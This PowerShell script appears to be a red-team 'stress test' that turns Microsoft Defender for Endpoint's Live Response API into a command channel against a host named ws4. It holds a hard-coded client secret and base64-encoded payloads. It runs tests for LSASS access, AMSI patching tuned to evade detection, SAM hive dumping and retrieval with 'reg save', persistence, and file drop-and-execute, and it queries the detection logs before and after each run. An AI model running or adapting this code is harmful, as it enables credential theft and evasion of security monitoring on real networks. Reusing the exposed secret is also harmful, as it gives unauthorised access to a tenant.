# ============================================================================
#   STRESS TEST ITERATION 2 - CREATIVE ATTACKER APPROACH
#   Based on LaraC2 proven techniques + chain analysis from Round 3
#
#   Key improvements:
#   1. NtOpenProcess (ntdll direct) for LSASS instead of OpenProcess (kernel32)
#   2. AMSI patch with E_INVALIDARG (0x80070057) instead of detected 0x01
#   3. RegOpenKeyEx + RegSaveKey with proper privilege escalation for SAM
#   4. Persistence testing (registry, eventlog, file, env, schtask, WMI, service)
#   5. Multi-command queue testing via API
#   6. VSS shadow copy for locked file access
#   7. Advanced Hunting OPSEC before/after
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"  # ws4
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 2 - CREATIVE ATTACKER APPROACH" -ForegroundColor Cyan
Write-Host "  LaraC2 Proven Techniques + Chain Analysis" -ForegroundColor Cyan
Write-Host "  Target: ws4 ($MachineId)" -ForegroundColor Cyan
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPERS
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token)
    $curlArgs = @(
        '-sS', '-w', '%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', 'HasParameters=true',
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    $httpCode = ""
    if ($outStr.Length -ge 3) { $httpCode = $outStr.Substring($outStr.Length - 3) }
    $ok = ($httpCode -eq "200" -or $httpCode -eq "201")
    return @{ OK = $ok; Code = $httpCode; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [hashtable]$CommandObj,
        [string]$Token,
        [int]$MaxWaitSec = 300
    )
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{
        Commands = @( $CommandObj )
        Comment = "iter2_test_$(Get-Date -Format 'HHmmss')"
    } | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $headers -Method POST -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        # Handle ActiveRequestAlreadyExists
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = $Matches[1]
            Write-Host "    Active request exists: $existingId - cancelling..." -ForegroundColor Yellow
            try {
                Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" `
                    -Headers $headers -Method POST -Body '{}' -ErrorAction SilentlyContinue
                Start-Sleep -Seconds 10
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
                    -Headers $headers -Method POST -Body $body
            } catch {
                return @{ Status = "FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "" }
            }
        } else {
            return @{ Status = "FAILED"; Output = "Submit failed: $_ | Body: $errBody"; ActionId = "" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "FAILED"; Output = "No action ID"; ActionId = "" } }
    Write-Host "    ActionID: $actionId" -ForegroundColor Gray

    # Poll for completion
    $waited = 0
    while ($waited -lt $MaxWaitSec) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq "Succeeded") {
                # Download result
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $headers
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = $resultText; ActionId = $actionId }
                } catch {
                    return @{ Status = "SUCCESS"; Output = "(download failed: $_)"; ActionId = $actionId }
                }
            } elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = ""
                if ($status.commands) { $errInfo = ($status.commands | ConvertTo-Json -Depth 3) }
                return @{ Status = "FAILED"; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch {
            Write-Host "    Poll error (${waited}s): $_" -ForegroundColor Yellow
        }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Timed out after ${MaxWaitSec}s"; ActionId = $actionId }
}

function Run-AdvancedQuery {
    param([string]$Query, [string]$Label)
    Write-Host "  [$Label] Querying..." -ForegroundColor Gray
    $body = @{ Query = $Query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $body
        $count = 0
        if ($resp.Results) { $count = $resp.Results.Count }
        Write-Host "  [$Label] $count results" -ForegroundColor $(if ($count -gt 0) { "Yellow" } else { "Green" })
        return $resp
    } catch {
        Write-Host "  [$Label] ERROR: $_" -ForegroundColor Red
        return $null
    }
}

# ========================================================================
#  PHASE 0: ADVANCED HUNTING PRE-TEST OPSEC
# ========================================================================
Write-Host "`n========== PHASE 0: PRE-TEST OPSEC BASELINE ==========" -ForegroundColor Magenta

$deviceName = "ws4"
$preAlerts = Run-AdvancedQuery -Label "PRE_ALERTS" -Query "DeviceAlertEvents | where DeviceName has '$deviceName' | where Timestamp > ago(1h) | summarize count() by AlertId, Title | order by count_ desc | take 20"
$preAmsi = Run-AdvancedQuery -Label "PRE_AMSI" -Query "DeviceEvents | where DeviceName has '$deviceName' | where ActionType == 'AntivirusDetection' | where Timestamp > ago(1h) | project Timestamp, ActionType, FileName, AdditionalFields | take 10"
$preProcess = Run-AdvancedQuery -Label "PRE_PROCS" -Query "DeviceProcessEvents | where DeviceName has '$deviceName' | where Timestamp > ago(30m) | where InitiatingProcessFileName =~ 'senseir.exe' | project Timestamp, FileName, ProcessCommandLine | take 10"
$preSummary = Run-AdvancedQuery -Label "PRE_SUMMARY" -Query "DeviceEvents | where DeviceName has '$deviceName' | where Timestamp > ago(1h) | summarize count() by ActionType | order by count_ desc | take 20"

# Show pre-test state
if ($preAlerts -and $preAlerts.Results) {
    Write-Host "  ALERTS:" -ForegroundColor Yellow
    foreach ($r in $preAlerts.Results) {
        Write-Host "    $($r.Title) (count=$($r.count_))" -ForegroundColor Yellow
    }
}
if ($preAmsi -and $preAmsi.Results) {
    Write-Host "  AMSI DETECTIONS:" -ForegroundColor Yellow
    foreach ($r in $preAmsi.Results) {
        $af = "$($r.AdditionalFields)"
        if ($af.Length -gt 100) { $af = $af.Substring(0, 100) + "..." }
        Write-Host "    $($r.Timestamp) | $($r.FileName) | $af" -ForegroundColor Yellow
    }
}
if ($preSummary -and $preSummary.Results) {
    Write-Host "  EVENT SUMMARY:" -ForegroundColor Cyan
    foreach ($r in $preSummary.Results) {
        Write-Host "    $($r.ActionType): $($r.count_)" -ForegroundColor Cyan
    }
}

# ========================================================================
#  PHASE 1: UPLOAD TEST SCRIPTS
# ========================================================================
Write-Host "`n========== PHASE 1: UPLOAD SCRIPTS ==========" -ForegroundColor Magenta

$scripts = @(
    @{ Name = "iter2_lsass_read.ps1";   File = "iter2_lsass_read.ps1" },
    @{ Name = "iter2_amsi_stealth.ps1";  File = "iter2_amsi_stealth.ps1" },
    @{ Name = "iter2_sam_direct.ps1";    File = "iter2_sam_direct.ps1" },
    @{ Name = "iter2_persist.ps1";       File = "iter2_persist.ps1" },
    @{ Name = "iter2_multiqueue.ps1";    File = "iter2_multiqueue.ps1" }
)

# Also upload B64 executor if not already there
$b64Script = @{ Name = "st3_b64exec.ps1"; File = "st3_b64exec.ps1" }

$uploadResults = @{}
foreach ($s in (@($b64Script) + $scripts)) {
    $filePath = Join-Path $scriptDir $s.File
    if (-not (Test-Path $filePath)) {
        Write-Host "  SKIP: $($s.Name) (file not found: $filePath)" -ForegroundColor Yellow
        continue
    }
    Write-Host "  Uploading $($s.Name)..." -NoNewline
    $ul = Upload-ScriptCurl -FileName $s.Name -FilePath $filePath -Token $token
    $uploadResults[$s.Name] = $ul
    if ($ul.OK) {
        Write-Host " OK ($($ul.Code))" -ForegroundColor Green
    } else {
        Write-Host " FAILED ($($ul.Code))" -ForegroundColor Red
        Write-Host "    Raw: $($ul.Raw)" -ForegroundColor Gray
    }
    Start-Sleep -Seconds 8
}

# ========================================================================
#  PHASE 2: EXECUTE TESTS
# ========================================================================
Write-Host "`n========== PHASE 2: EXECUTE TESTS ==========" -ForegroundColor Magenta

$results = @{}

# --- TEST 1: LSASS Direct Read (LaraC2 NtOpenProcess) ---
Write-Host "`n[TEST_1] LSASS Direct Read (NtOpenProcess ntdll)" -ForegroundColor Yellow
$cmd1 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter2_lsass_read.ps1" }
    )
}
$results["T1_LSASS"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd1 -Token $token
Write-Host "  Status: $($results['T1_LSASS'].Status)" -ForegroundColor $(if ($results['T1_LSASS'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 2: AMSI Stealth Patch (E_INVALIDARG) ---
Write-Host "`n[TEST_2] AMSI Stealth Patch (E_INVALIDARG 0x80070057)" -ForegroundColor Yellow
$cmd2 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter2_amsi_stealth.ps1" }
    )
}
$results["T2_AMSI"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd2 -Token $token
Write-Host "  Status: $($results['T2_AMSI'].Status)" -ForegroundColor $(if ($results['T2_AMSI'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 3: SAM Direct Registry Access ---
Write-Host "`n[TEST_3] SAM/SYSTEM/SECURITY Direct Registry Access" -ForegroundColor Yellow
$cmd3 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter2_sam_direct.ps1" }
    )
}
$results["T3_SAM"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd3 -Token $token
Write-Host "  Status: $($results['T3_SAM'].Status)" -ForegroundColor $(if ($results['T3_SAM'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 4: Persistence ---
Write-Host "`n[TEST_4] Persistence (Registry, EventLog, File, Env, SchTask, WMI, Service)" -ForegroundColor Yellow
$cmd4 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter2_persist.ps1" }
    )
}
$results["T4_PERSIST"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd4 -Token $token
Write-Host "  Status: $($results['T4_PERSIST'].Status)" -ForegroundColor $(if ($results['T4_PERSIST'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 5: Multi-Command + Creative Bypasses ---
Write-Host "`n[TEST_5] Multi-Command + DPAPI + VSS + Token + Network" -ForegroundColor Yellow
$cmd5 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "iter2_multiqueue.ps1" }
    )
}
$results["T5_MULTI"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd5 -Token $token
Write-Host "  Status: $($results['T5_MULTI'].Status)" -ForegroundColor $(if ($results['T5_MULTI'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 6: B64 Executor - AMSI-patched code execution ---
Write-Host "`n[TEST_6] B64 Executor - Chained AMSI patch + cred access" -ForegroundColor Yellow
# This chains: enable privileges, check PPL, enum tokens, read DPAPI keys
$chainedCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== B64 CHAINED EXECUTION ==="

# Chain 1: Check if AMSI is already patched in this session
$amsiDll = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer(
    (Add-Type -MemberDefinition '[DllImport("kernel32.dll")]public static extern IntPtr GetModuleHandle(string m);[DllImport("kernel32.dll")]public static extern IntPtr GetProcAddress(IntPtr h,string p);' -Name "K32" -Namespace "W32" -PassThru)::GetProcAddress(
        [W32.K32]::GetModuleHandle("amsi.dll"), "AmsiScanBuffer"),
    [Func[IntPtr]]
) 2>$null
Write-Output "AMSI module check complete"

# Chain 2: Enumerate all tokens we can access
$allTokens = Get-Process | Where-Object { $_.Id -ne 0 -and $_.Id -ne 4 } | Select-Object -First 20 | ForEach-Object {
    try {
        $name = $_.ProcessName
        $pid = $_.Id
        "$name($pid)"
    } catch { }
}
Write-Output "Processes: $($allTokens -join ', ')"

# Chain 3: SYSTEM hive syskey extraction test
try {
    $bootKeyParts = @('JD', 'Skew1', 'GBG', 'Data')
    $accessible = 0
    foreach ($part in $bootKeyParts) {
        $regPath = "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$part"
        if (Test-Path $regPath) { $accessible++ }
    }
    Write-Output "Boot key parts accessible: $accessible/4"
} catch { Write-Output "Boot key check failed: $_" }

# Chain 4: WDigest UseLogonCredential check
try {
    $wdPath = 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest'
    $ulc = Get-ItemProperty -Path $wdPath -Name 'UseLogonCredential' -ErrorAction SilentlyContinue
    Write-Output "WDigest UseLogonCredential: $(if($ulc){"$($ulc.UseLogonCredential)"}else{'NOT_SET(default=0)'})"
} catch { Write-Output "WDigest check: $_" }

Write-Output "=== CHAIN DONE ==="
'@
$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($chainedCode))
$cmd6 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $b64Payload }
    )
}
$results["T6_B64CHAIN"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd6 -Token $token
Write-Host "  Status: $($results['T6_B64CHAIN'].Status)" -ForegroundColor $(if ($results['T6_B64CHAIN'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 7: Multi-command API Queue Test ---
Write-Host "`n[TEST_7] Multi-Command API Queue (PutFile + RunScript in one request)" -ForegroundColor Yellow
# Test sending multiple commands in one API call
$multiBody = @{
    Commands = @(
        @{
            type = "RunScript"
            params = @(
                @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
                @{ key = "Args"; value = ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI_CMD_1_OK"'))) }
            )
        },
        @{
            type = "RunScript"
            params = @(
                @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
                @{ key = "Args"; value = ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI_CMD_2_OK"; Get-Date'))) }
            )
        }
    )
    Comment = "iter2_multiqueue_test"
} | ConvertTo-Json -Depth 5

Write-Host "    Submitting multi-command request..." -ForegroundColor Gray
try {
    $multiResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $multiBody
    $multiActionId = $multiResp.id
    Write-Host "    Multi-command ActionID: $multiActionId" -ForegroundColor Gray

    # Wait for it
    $waited = 0
    $maxWait = 300
    while ($waited -lt $maxWait) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$multiActionId" -Headers $jsonH
            if ($status.status -eq "Succeeded") {
                # Download BOTH results
                $multiOutput = ""
                for ($idx = 0; $idx -lt 2; $idx++) {
                    try {
                        $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$multiActionId/GetLiveResponseResultDownloadLink(index=$idx)" -Headers $jsonH
                        $resultText = Invoke-RestMethod -Uri $dlLink.value
                        $multiOutput += "`n--- CMD $($idx+1) ---`n$resultText"
                    } catch {
                        $multiOutput += "`n--- CMD $($idx+1) ---`nDownload failed: $_"
                    }
                }
                $results["T7_MULTIQUEUE"] = @{ Status = "SUCCESS"; Output = $multiOutput; ActionId = $multiActionId }
                break
            } elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = if ($status.commands) { $status.commands | ConvertTo-Json -Depth 3 } else { "$($status.status)" }
                $results["T7_MULTIQUEUE"] = @{ Status = "FAILED"; Output = "Action $($status.status): $errInfo"; ActionId = $multiActionId }
                break
            }
        } catch { }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    if ($waited -ge $maxWait) {
        $results["T7_MULTIQUEUE"] = @{ Status = "TIMEOUT"; Output = "Timed out"; ActionId = $multiActionId }
    }
} catch {
    $errBody = ""
    if ($_.Exception.Response) {
        try {
            $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
            $errBody = $sr.ReadToEnd()
        } catch {}
    }
    $results["T7_MULTIQUEUE"] = @{ Status = "FAILED"; Output = "Submit error: $_ | $errBody"; ActionId = "" }
}
Write-Host "  Status: $($results['T7_MULTIQUEUE'].Status)" -ForegroundColor $(if ($results['T7_MULTIQUEUE'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 8: Forbidden Char Code Injection (enhanced) ---
Write-Host "`n[TEST_8] Forbidden Char Code Injection via Args" -ForegroundColor Yellow
# Test executing actual PowerShell commands through Args semicolons
$injectionPayload = 'Write-Output INJECT_START; whoami /priv | Select-String SeDebug; Write-Output INJECT_END'
$cmd8 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($injectionPayload))) }
    )
}
$results["T8_INJECT"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd8 -Token $token
Write-Host "  Status: $($results['T8_INJECT'].Status)" -ForegroundColor $(if ($results['T8_INJECT'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 9: GetFile - Exfiltrate SAM/SYSTEM hives via API ---
Write-Host "`n[TEST_9] GetFile - Retrieve files from device via API" -ForegroundColor Yellow
# First run a script that copies hives to temp, then GetFile retrieves them
$hiveCode = 'try { reg save HKLM\SAM $env:TEMP\sam_exfil.hiv /y 2>&1; if(Test-Path "$env:TEMP\sam_exfil.hiv"){$sz=(Get-Item "$env:TEMP\sam_exfil.hiv").Length; Write-Output "SAM_SAVED=$sz"} else {Write-Output "SAM_SAVE_FAILED"} } catch { Write-Output "ERROR: $_" }'
$getFileBody = @{
    Commands = @(
        @{
            type = "RunScript"
            params = @(
                @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
                @{ key = "Args"; value = ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($hiveCode))) }
            )
        },
        @{
            type = "GetFile"
            params = @(
                @{ key = "Path"; value = "C:\\Windows\\TEMP\\sam_exfil.hiv" }
            )
        }
    )
    Comment = "iter2_getfile_test"
} | ConvertTo-Json -Depth 5

Write-Host "    Submitting RunScript+GetFile chain..." -ForegroundColor Gray
try {
    $gfResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $getFileBody
    $gfActionId = $gfResp.id
    Write-Host "    GetFile ActionID: $gfActionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt 300) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$gfActionId" -Headers $jsonH
            if ($status.status -eq "Succeeded" -or $status.status -eq "Failed") {
                $gfOutput = ""
                # Get RunScript result (index 0)
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$gfActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $jsonH
                    $gfOutput += "Script: " + (Invoke-RestMethod -Uri $dlLink.value)
                } catch { $gfOutput += "Script download failed: $_" }
                # Get GetFile result (index 1)
                try {
                    $dlLink2 = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$gfActionId/GetLiveResponseResultDownloadLink(index=1)" -Headers $jsonH
                    $gfOutput += "`nGetFile: DOWNLOAD_LINK_AVAILABLE (size check only - not downloading)"
                } catch { $gfOutput += "`nGetFile: $_ " }
                # Get command statuses
                if ($status.commands) {
                    foreach ($cmd in $status.commands) {
                        $gfOutput += "`nCmd[$($cmd.index)]: $($cmd.commandStatus) errors=$($cmd.errors -join ',')"
                    }
                }
                $results["T9_GETFILE"] = @{ Status = $status.status; Output = $gfOutput; ActionId = $gfActionId }
                break
            }
        } catch { }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    if ($waited -ge 300) {
        $results["T9_GETFILE"] = @{ Status = "TIMEOUT"; Output = "Timed out"; ActionId = $gfActionId }
    }
} catch {
    $errBody = ""
    if ($_.Exception.Response) {
        try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    }
    $results["T9_GETFILE"] = @{ Status = "FAILED"; Output = "Submit: $_ | $errBody"; ActionId = "" }
}
Write-Host "  Status: $($results['T9_GETFILE'].Status)" -ForegroundColor $(if ($results['T9_GETFILE'].Status -eq 'SUCCESS' -or $results['T9_GETFILE'].Status -eq 'Succeeded') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 10: Event Log + Defender Log Reading from Inside VM ---
Write-Host "`n[TEST_10] Internal Event Log + Defender Log Reading" -ForegroundColor Yellow
$logReadCode = @'
$ErrorActionPreference = "Continue"
Write-Output "=== INTERNAL LOG READING ==="

# 1. Defender Operational Log (what does Defender see?)
Write-Output "[DEFENDER_OPERATIONAL]"
try {
    $defLogs = Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" -MaxEvents 20 -ErrorAction Stop
    Write-Output "  Total recent events: $($defLogs.Count)"
    foreach ($ev in $defLogs) {
        $msg = $ev.Message
        if ($msg.Length -gt 150) { $msg = $msg.Substring(0, 150) + "..." }
        Write-Output "  [$($ev.TimeCreated)] ID=$($ev.Id) Level=$($ev.LevelDisplayName) $msg"
    }
} catch { Write-Output "  Defender log error: $_" }

# 2. Security Log (logon events, privilege use)
Write-Output "`n[SECURITY_LOG]"
try {
    $secLogs = Get-WinEvent -LogName Security -MaxEvents 10 -ErrorAction Stop
    foreach ($ev in $secLogs) {
        $msg = $ev.Message
        if ($msg.Length -gt 100) { $msg = $msg.Substring(0, 100) + "..." }
        Write-Output "  [$($ev.TimeCreated)] ID=$($ev.Id) $msg"
    }
} catch { Write-Output "  Security log: $_" }

# 3. PowerShell Operational Log (our own executions)
Write-Output "`n[POWERSHELL_LOG]"
try {
    $psLogs = Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -MaxEvents 10 -ErrorAction Stop
    foreach ($ev in $psLogs) {
        $msg = $ev.Message
        if ($msg.Length -gt 150) { $msg = $msg.Substring(0, 150) + "..." }
        Write-Output "  [$($ev.TimeCreated)] ID=$($ev.Id) $msg"
    }
} catch { Write-Output "  PS log: $_" }

# 4. SenseIR/MDE specific logs
Write-Output "`n[SENSE_LOGS]"
$senseLogs = @(
    "Microsoft-Windows-SENSE/Operational",
    "Microsoft-Windows-SenseIR/Operational"
)
foreach ($logName in $senseLogs) {
    try {
        $evts = Get-WinEvent -LogName $logName -MaxEvents 5 -ErrorAction Stop
        Write-Output "  [$logName] $($evts.Count) events:"
        foreach ($ev in $evts) {
            $msg = $ev.Message
            if ($msg.Length -gt 120) { $msg = $msg.Substring(0, 120) + "..." }
            Write-Output "    [$($ev.TimeCreated)] ID=$($ev.Id) $msg"
        }
    } catch { Write-Output "  [$logName] Not found or empty: $_" }
}

# 5. AMSI log (if AMSI logged our patch attempt)
Write-Output "`n[AMSI_LOG]"
try {
    $amsiLogs = Get-WinEvent -LogName "Microsoft-Windows-AMSI/Operational" -MaxEvents 10 -ErrorAction Stop
    Write-Output "  AMSI events: $($amsiLogs.Count)"
    foreach ($ev in $amsiLogs) {
        Write-Output "  [$($ev.TimeCreated)] ID=$($ev.Id) Level=$($ev.LevelDisplayName)"
    }
} catch { Write-Output "  AMSI log: $_" }

Write-Output "=== DONE ==="
'@
$cmd10 = @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($logReadCode))) }
    )
}
$results["T10_LOGS"] = Execute-AndWait -MachineId $MachineId -CommandObj $cmd10 -Token $token
Write-Host "  Status: $($results['T10_LOGS'].Status)" -ForegroundColor $(if ($results['T10_LOGS'].Status -eq 'SUCCESS') { 'Green' } else { 'Red' })
Start-Sleep -Seconds 10

# --- TEST 11: PutFile Abuse - Drop executable to device ---
Write-Host "`n[TEST_11] PutFile + RunScript chain (drop then execute)" -ForegroundColor Yellow
$putRunBody = @{
    Commands = @(
        @{
            type = "PutFile"
            params = @(
                @{ key = "FileName"; value = "st3_b64exec.ps1" }
            )
        },
        @{
            type = "RunScript"
            params = @(
                @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
                @{ key = "Args"; value = ([Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "PUTFILE_CHAIN_OK"; Get-ChildItem "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads" | Select-Object Name,Length | Format-Table'))) }
            )
        }
    )
    Comment = "iter2_putfile_chain"
} | ConvertTo-Json -Depth 5

try {
    $pfResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
        -Headers $jsonH -Method POST -Body $putRunBody
    $pfActionId = $pfResp.id
    Write-Host "    PutFile+Run ActionID: $pfActionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt 300) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$pfActionId" -Headers $jsonH
            if ($status.status -eq "Succeeded" -or $status.status -eq "Failed") {
                $pfOutput = "Action: $($status.status)`n"
                if ($status.commands) {
                    foreach ($cmd in $status.commands) {
                        $pfOutput += "Cmd[$($cmd.index)]: type=$($cmd.command.type) status=$($cmd.commandStatus) errors=$($cmd.errors -join ',')`n"
                    }
                }
                # Get RunScript result (index 1 since PutFile is index 0)
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$pfActionId/GetLiveResponseResultDownloadLink(index=1)" -Headers $jsonH
                    $pfOutput += "RunScript output: " + (Invoke-RestMethod -Uri $dlLink.value)
                } catch { $pfOutput += "RunScript download: $_" }
                $results["T11_PUTFILE"] = @{ Status = $status.status; Output = $pfOutput; ActionId = $pfActionId }
                break
            }
        } catch { }
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    if ($waited -ge 300) {
        $results["T11_PUTFILE"] = @{ Status = "TIMEOUT"; Output = "Timed out"; ActionId = $pfActionId }
    }
} catch {
    $errBody = ""
    if ($_.Exception.Response) {
        try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    }
    $results["T11_PUTFILE"] = @{ Status = "FAILED"; Output = "Submit: $_ | $errBody"; ActionId = "" }
}
Write-Host "  Status: $($results['T11_PUTFILE'].Status)" -ForegroundColor $(if ($results['T11_PUTFILE'].Status -eq 'SUCCESS' -or $results['T11_PUTFILE'].Status -eq 'Succeeded') { 'Green' } else { 'Red' })

# ========================================================================
#  PHASE 3: ADVANCED HUNTING POST-TEST OPSEC
# ========================================================================
Write-Host "`n========== PHASE 3: POST-TEST OPSEC CHECK ==========" -ForegroundColor Magenta
Start-Sleep -Seconds 30  # Wait for telemetry to propagate

$postAlerts = Run-AdvancedQuery -Label "POST_ALERTS" -Query "DeviceAlertEvents | where DeviceName has '$deviceName' | where Timestamp > ago(1h) | summarize count() by AlertId, Title | order by count_ desc | take 20"
